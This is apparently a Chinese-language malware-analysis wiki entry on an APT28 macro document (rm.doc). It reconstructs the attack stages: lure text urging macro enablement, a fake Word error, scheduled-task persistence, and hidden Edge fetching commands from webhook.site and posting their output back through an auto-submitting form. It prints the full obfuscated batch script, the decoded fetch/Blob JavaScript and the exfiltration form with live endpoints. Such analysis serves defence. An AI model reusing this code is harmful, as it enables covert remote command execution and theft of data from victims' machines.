# [sample] 俄罗斯 GRU APT28 双向隐蔽浏览器 C2 宏文档 rm.doc（监控 Downloads\*.a56 取指令 + 拼接 .htm/.xhtml 经浏览器自动表单回传 + 清理下载痕迹实样）

* **攻击类型**：APT 定向鱼叉投递 · OOXML 诱点启用宏（Enable Content）+ 假 Word 报错弹窗掩护 + 借合法浏览器异步 Blob 下载 `.a56` 指令并经自动提交 HTML 表单双向隐蔽 C2 通信
* **活跃时间与地区**：2026-10-20（样本捕获入库；计划任务触发模板 `StartBoundary` 为 `2020-05-04T00:20:47`） · 归属俄罗斯总参谋部情报总局（GRU）下属 APT28（Fancy Bear / Forest Blizzard），完整揭示第 44/50 波 HTML 表单回传链的指令下发与回收闭环 · 原文未披露具体受害国家、发案数与感染量统计
* **涉事软件与样本**：伪装文件名 `rm.doc`（实际文件格式为 36,873 字节 OOXML ZIP 容器，24 个条目，扩展名伪标为 `.doc`） · 归属家族 `APT28-BrowserFormC2-DOC`（`APT28`） · 指令下载端点 `https://webhook.site/91072f31-eda0-4ab5-91f0-5336538e2a56`（浏览器 Blob 强制下载为 `91072f31-eda0-4ab5-91f0-5336538e2a56.a56`） · 表单数据回传端点 `https://webhook.site/7245f9e9-e16f-4a9b-8bbc-5e7f7b92df9c` · 计划任务与载荷路径 `%userprofile%\91072f31-eda0-4ab5-91f0-5336538e2a56.{xml,vbs,bat,htm,xhtml}` 及 `%userprofile%\Downloads\*.a56` · 滥用系统进程 `WINWORD.EXE`、`msedge.exe`、`schtasks` · SHA-256：`6678049918dda2d5859de0a95e0573fec9496c62bbe72967ae0d3deeb5bda68f` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28-BrowserFormC2-DOC_6678049918dd_6678049918dda2d5859de0a95e0573fec9496c62bbe72967ae0d3deeb5bda68f.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28-BrowserFormC2-DOC_6678049918dda2d5.doc`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：鱼叉文档投递与「内容未显示」诱导启用宏

* **行为序列与强迫交互**：
  1. 攻击者向目标投递扩展名伪装为 `.doc` 的 OOXML 含宏文档 `rm.doc`（36,873 字节）。
  2. 打开文档后，正文（`word/document.xml`）未展示实际内容，仅显示提示语诱导受害者点击 Word 顶部安全警告栏中的「Enable Content」按钮。
* **真实诱骗原话 / 界面文案**：

> **【文档正文诱点启用宏提示文案（`word/document.xml`）】**
> * `"The document content is not displayed, click the \"Enable Content\" button above."`（文档内容未显示，请点击上方的「启用内容」按钮。）

#### 阶段 2：假报错弹窗掩护下的环境变量切片与 `PT61M` 持久化

* **行为序列与强迫交互**：
  1. 受害者点击「Enable Content」后，`word/vbaProject.bin`（19,456 字节）内 `AutoOpen` 宏随即运行，在 `%userprofile%\` 下生成以 UUID `91072f31-eda0-4ab5-91f0-5336538e2a56` 命名的 `.vbs`、`.bat`、`.htm`、`.xhtml` 与任务 `.xml` 文件。
  2. 宏调用 `schtasks /create /xml "%userprofile%\91072f31-eda0-4ab5-91f0-5336538e2a56.xml" /tn 91072f31-eda0-4ab5-91f0-5336538e2a56 /f` 创建 `<Author>SYSTEM</Author>`、重复间隔为 **`PT61M`（每 61 分钟）** 的计划任务并立即删除 `.xml` 文件；同时弹窗显示伪造的 Word 打开失败报错信息（`MsgBox`）以掩盖后台持久化行为。
* **真实诱骗原话 / 界面文案**：

> **【宏触发后伪造 Word 文件读取错误弹窗文案（`word/vbaProject.bin` `MsgBox`）】**
> * `"Word experienced an error trying to open the file.\nTry these suggestions.\n* Check the file permissions for the document or drive.\n* Make sure there is sufficient free memory and disk space.\n* Open the file with the Text Recovery converter."`（Word 尝试打开文件时遇到错误。请尝试以下建议：检查文档或驱动器的文件权限；确保有足够的可用内存和磁盘空间；使用文本恢复转换器打开该文件。）

#### 阶段 3：浏览器异步 `fetch` + Blob 下载 `.a56` 远控指令并执行

* **行为序列与强迫交互**：
  1. 批处理通过环境变量逐段拼接敏感命令关键词：`set m1=msed` / `set m2=ge.e` / `set m3=xe`（`msedge.exe`）、`set s1=sta ` / `set s2=rt`（`start`）、`set c1=c ` / `set c2=all `（`call`）、`set d1=d ` / `set d2=el`（`del`）、`set t1=ty` / `set t2=pe`（`type`）、`set tk1=tas` / `set tk2=kkill`（`taskkill`）、`set cp1=co ` / `set cp2=py `（`copy`）。
  2. 脚本先清理 `%userprofile%\Downloads\` 下的旧 `.a56`、`.tmp`、`.crdownload` 文件并强杀 `msedge.exe`，随后在屏幕外（`--window-size=1,1 --window-position=10000,10000 --ignore-certificate-errors`）启动 `msedge.exe` 加载 Base64 编码的 `data:text/html` 脚本。
  3. 该脚本在浏览器内异步 `fetch('https://webhook.site/91072f31-eda0-4ab5-91f0-5336538e2a56')` 获取响应体转为 `Blob`，动态创建 `<a download="91072f31-eda0-4ab5-91f0-5336538e2a56.a56">` 并模拟点击（`link.click()`）将远控命令落地至 `%userprofile%\Downloads\*.a56`。
  4. 等待 20 秒后，批处理将 `Downloads\*.a56` 内容通过 `type` 重定向写入随机命名的 `%userprofile%\%fileout%.cmd` 并删除原 `.a56`，随后以 `call "%userprofile%\%fileout%.cmd" >> "%userprofile%\%fileout%" 2>&1` 执行指令并捕获全部标准输出与错误回显。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：夹心拼接自动提交 HTML 表单回传回显并清理全套痕迹

* **行为序列与强迫交互**：
  1. 批处理调用环境变量拼出的 `copy` 命令，将表单前缀 `91072f31-eda0-4ab5-91f0-5336538e2a56.htm`、命令输出文件 `%fileout%` 与表单后缀 `91072f31-eda0-4ab5-91f0-5336538e2a56.xhtml` 三者夹心合并为 `%userprofile%\%fileout%.html`。
  2. 强杀前序 `msedge.exe` 后再次以屏外参数启动 `msedge.exe` 打开 `%fileout%.html`，触发 `<body onload='document.forms[0].submit()'>` 将 `<textarea name='w3review'>` 中的命令输出以 HTTP POST 自动回传至 `https://webhook.site/7245f9e9-e16f-4a9b-8bbc-5e7f7b92df9c`。
  3. 等待 20 秒完成回传后，强删 `%fileout%.cmd`、`%fileout%` 与 `%fileout%.html` 并再次终止 `msedge.exe`，完成零直连 Socket 的双向浏览器 C2 闭环。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **OOXML 容器特征（实样 `66780499...doc`，36,873 字节）**：
  * 实测文件头魔数为 `50 4B 03 04`（OOXML ZIP 容器，24 个条目），核心 VBA 宏载荷位于 `word/vbaProject.bin`（19,456 字节）。
* **环境变量命令切片、异步 Blob 下载与自动表单回传核心代码（`word/vbaProject.bin` 实测提取）**：
```bat
@echo off
set m1=msed
set m2=ge.e
set m3=xe
set s1=sta 
set s2=rt
set c1=c 
set c2=all 
set d1=d 
set d2=el
set t1=ty
set t2=pe
set tk1=tas
set tk2=kkill
set cp1=co 
set cp2=py 
%d1%%d2% /q /f "%userprofile%\Downloads\*.a56" 
%d1%%d2% /q /f "%userprofile%\Downloads\*.tmp" 
%d1%%d2% /q /f "%userprofile%\Downloads\*.crdownload"
%tk1%%tk2% /f /im %m1%%m2%%m3% 
%s1%%s2% "" %m1%%m2%%m3% --window-size=1,1 --window-position=10000,10000 --ignore-certificate-errors data:text/html;base64,PHNjcmlwdD4oYXN5bmMg...
timeout 20 
set fileout=%random%%random%%random%.a56 
%t1%%t2% "%userprofile%\Downloads\*.a56" >> "%userprofile%\%fileout%.cmd"
%d1%%d2% /q /f "%userprofile%\Downloads\*.a56" 
%c1%%c2% "%userprofile%\%fileout%.cmd" >> "%userprofile%\%fileout%" 2>&1 
%cp1%%cp2% "%userprofile%\91072f31-eda0-4ab5-91f0-5336538e2a56.htm" + "%userprofile%\%fileout%" + "%userprofile%\91072f31-eda0-4ab5-91f0-5336538e2a56.xhtml" "%userprofile%\%fileout%.html"
%tk1%%tk2% /f /im %m1%%m2%%m3% 
%s1%%s2% "" %m1%%m2%%m3% --window-size=1,1 --window-position=10000,10000 --ignore-certificate-errors "%userprofile%\%fileout%.html"
timeout 20 
%d1%%d2% /q /f "%userprofile%\%fileout%.cmd" 
%d1%%d2% /q /f "%userprofile%\%fileout%" 
%d1%%d2% /q /f "%userprofile%\%fileout%.html"
%tk1%%tk2% /f /im %m1%%m2%%m3% 
```
* **解码后的浏览器内联 Blob 下载脚本（`data:text/html;base64,...`）与自动提交表单**：
```html
<!-- 1. Base64 解码后的浏览器自动下载 .a56 指令脚本 -->
<script>(async ()=>{const response=await fetch('https://webhook.site/91072f31-eda0-4ab5-91f0-5336538e2a56');const blob=await response.blob();const link=document.createElement('a');link.href=URL.createObjectURL(blob);link.download='91072f31-eda0-4ab5-91f0-5336538e2a56.a56';document.body.appendChild(link);link.click();document.body.removeChild(link);URL.revokeObjectURL(link.href);})();</script>

<!-- 2. 表单夹心模板 (.htm + 命令输出 + .xhtml) -->
<!DOCTYPE html><html><body onload='document.forms[0].submit()'><form action='https://webhook.site/7245f9e9-e16f-4a9b-8bbc-5e7f7b92df9c' method='post'><textarea name='w3review'>
...
</textarea></form></body></html>
```
* **静态与行为对抗特点**：
  * **环境变量切片混淆**：将 `msedge.exe`、`start`、`call`、`del`、`type`、`taskkill`、`copy` 全部拆分为环境变量再拼接，躲避对 `.bat` 脚本关键字的静态扫描。
  * **浏览器即 C2 零直连通道**：借助 `Downloads` 文件夹作为浏览器与批处理之间的异步投递信箱（`*.a56`），再通过浏览器表单自动提交回收执行结果，全程仅由白名单进程 `msedge.exe` 产生常规 HTTPS 流量，并在 20 秒窗口后清理 `.a56`、`.tmp`、`.crdownload` 及中间输出文件。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`6678049918dda2d5859de0a95e0573fec9496c62bbe72967ae0d3deeb5bda68f`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28-BrowserFormC2-DOC_6678049918dd_6678049918dda2d5859de0a95e0573fec9496c62bbe72967ae0d3deeb5bda68f.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28-BrowserFormC2-DOC_6678049918dda2d5.doc`
